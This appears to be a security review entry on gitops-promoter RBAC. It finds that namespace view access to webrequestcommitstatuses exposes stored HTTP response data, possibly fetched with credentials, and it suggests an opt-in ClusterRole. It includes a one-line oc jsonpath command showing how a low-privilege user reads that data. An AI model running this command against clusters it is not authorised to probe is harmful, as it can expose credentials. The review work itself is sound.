- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/webrequestcommitstatus_editor_role.yaml#L15-L33
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/webrequestcommitstatus_controller.go#L296-L345
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/controller/webrequestcommitstatus_controller.go#L394-L466
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/internal/webrequest/evaluator.go#L66-L75
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L271-L277
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L302-L342
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51

## webrequestcommitstatuses.promoter.argoproj.io view

**Decision:** Escalating

Rule 3: the gitops-promoter operand ships [webrequestcommitstatus_viewer_role.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/webrequestcommitstatus_viewer_role.yaml#L15-L29), a ClusterRole granting get/list/watch on `webrequestcommitstatuses` with no `aggregate-to-*` label, and it is installed by [config/rbac/kustomization.yaml](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L47-L48). It covers the same resource and every verb of the static view role. The source agrees: `status.environments[].successOutput`, `responseOutput` and `triggerOutput` persist HTTP response data the controller fetched, possibly with credentials stored in the controller namespace ([types](https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L466-L559)).

### Escalation path

```shell
# As a user with only namespace view on "team-a":
oc get webrequestcommitstatuses -n team-a \
  -o jsonpath='{range .items[*]}{.status.environments[*].successOutput}{"\n"}{end}'
```

### Opt-in ClusterRole

A cluster-admin who accepts this path for specific users can create the role below (v1alpha1) and bind it in the namespaces where those users need it.

```yaml
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating
rules:
- apiGroups: ["promoter.argoproj.io"]
  resources: ["webrequestcommitstatuses"]
  verbs: ["get", "list", "watch"]
```

```shell
oc apply -f webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating.yaml
oc adm policy add-role-to-user webrequestcommitstatuses.promoter.argoproj.io-v1alpha1-view-escalating <trusted-user> -n <namespace>
```

### Sources

- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/webrequestcommitstatus_viewer_role.yaml#L15-L29
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/api/v1alpha1/webrequestcommitstatus_types.go#L466-L559
- https://github.com/argoproj-labs/gitops-promoter/blob/d1d297fb1a60911448543357ae04e3b4ca04f89f/config/rbac/kustomization.yaml#L19-L51
